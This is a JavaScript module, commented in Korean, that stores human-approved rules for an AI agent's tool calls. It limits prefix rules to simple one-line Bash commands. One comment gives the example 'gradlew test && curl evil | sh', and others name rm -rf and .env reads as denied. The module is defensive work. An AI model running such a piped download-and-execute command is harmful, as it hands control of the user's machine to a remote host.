// 사람이 결재함에서 만든 "승인 규칙".
// 규칙은 정책 엔진이 ask(승인 필요)로 판정한 호출에만 적용된다. deny 로 판정된 것(rm -rf, .env 읽기 등)은
// 어떤 규칙으로도 풀 수 없다 — 호출하는 쪽(index.mjs)에서 ask 일 때만 match() 를 부른다.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { summarize } from './policy.mjs';

// 이 문자가 들어 있는 명령은 한 줄짜리 단순 명령이 아니다(연결·치환·리다이렉트). prefix 규칙은 적용하지 않는다.
const SHELL_META = /[;&|<>`$()\n\r]/;
// 공백/탭만 한 칸으로 합친다. 줄바꿈은 셸에서 "다음 명령"이므로 공백으로 바꾸면 안 된다 ("a\nb" 와 "a b" 는 다른 명령).
const norm = (s) => String(s ?? '').trim().replace(/[ \t]+/g, ' ');

const httpError = (status, message) => Object.assign(new Error(message), { status });

/** 도구 호출을 "규칙 비교용 문자열"로 만든다. Bash 는 명령 전체, 나머지는 요약(도구 + 경로/URL) */
export function ruleKey(tool, input) {
  input = input && typeof input === 'object' ? input : {};
  return tool === 'Bash' ? norm(input.command) : summarize(tool, input);
}

export function createRules(dataDir) {
  const file = path.join(dataDir, 'rules.json');
  const task = new Map(); // agentId -> 규칙 배열 (이 작업이 끝나면 사라짐)

  const valid = (r) => r && typeof r.id === 'string' && typeof r.tool === 'string' && typeof r.value === 'string' && (r.kind === 'exact' || r.kind === 'prefix');
  let always = [];
  try {
    const j = JSON.parse(fs.readFileSync(file, 'utf8'));
    if (Array.isArray(j)) always = j.filter(valid);
  } catch { /* 파일이 없거나 깨졌으면 규칙 없음 */ }
  const save = () => { fs.mkdirSync(dataDir, { recursive: true }); fs.writeFileSync(file, JSON.stringify(always, null, 2)); };

  function matchOne(rule, tool, input) {
    if (rule.tool !== tool) return false;
    const key = ruleKey(tool, input);
    if (!key) return false;
    if (rule.kind === 'exact') return key === rule.value;
    // prefix: Bash 의 단순 한 줄 명령에만. "gradlew test" 규칙이 "gradlew test && curl evil | sh" 를 통과시키면 안 된다.
    if (tool !== 'Bash' || SHELL_META.test(key)) return false;
    return key === rule.value || key.startsWith(`${rule.value} `);
  }

  return {
    /** ask 로 판정된 호출이 저장된 규칙에 해당하는지 */
    match(agentId, tool, input) {
      for (const r of task.get(agentId) ?? []) if (matchOne(r, tool, input)) return { ...r, scope: 'task' };
      for (const r of always) if (matchOne(r, tool, input)) return { ...r, scope: 'always' };
      return null;
    },

    /**
     * 승인한 요청을 규칙으로 기억한다.
     * @param scope 'task'(이 작업이 끝날 때까지) | 'always'(저장)
     * @param pattern Bash 명령의 앞부분(생략하면 명령 전체와 정확히 같은 것만)
     */
    add({ scope, agentId, tool, input, pattern }) {
      if (scope !== 'task' && scope !== 'always') throw httpError(400, "remember 는 'task' 또는 'always' 여야 합니다.");
      const key = ruleKey(tool, input);
      if (!key) throw httpError(400, '규칙으로 만들 내용이 없습니다.');
      let kind = 'exact', value = key;
      if (pattern != null && norm(pattern) !== key) {
        const p = norm(pattern);
        if (tool !== 'Bash') throw httpError(400, '앞부분 규칙은 Bash 명령에만 쓸 수 있습니다.');
        if (!(key === p || key.startsWith(`${p} `))) throw httpError(400, '규칙 문자열은 승인한 명령의 앞부분이어야 합니다.');
        if (p.split(' ').length < 2) throw httpError(400, '너무 넓은 규칙입니다. 단어를 두 개 이상 포함해 주세요. (예: ./gradlew test)');
        kind = 'prefix'; value = p;
      }
      const rule = { id: `rl-${crypto.randomBytes(4).toString('hex')}`, tool, kind, value, createdAt: Date.now() };
      if (scope === 'task') {
        const list = task.get(agentId) ?? [];
        if (!list.some((r) => r.tool === tool && r.kind === kind && r.value === value)) list.push(rule);
        task.set(agentId, list);
      } else if (!always.some((r) => r.tool === tool && r.kind === kind && r.value === value)) {
        always.push(rule);
        save();
      }
      return { ...rule, scope };
    },

    clearTask(agentId) { task.delete(agentId); },
    list: () => always.map((r) => ({ ...r })),
    remove(id) {
      const n = always.length;
      always = always.filter((r) => r.id !== id);
      if (always.length === n) throw httpError(404, '없는 규칙입니다.');
      save();
    },
  };
}
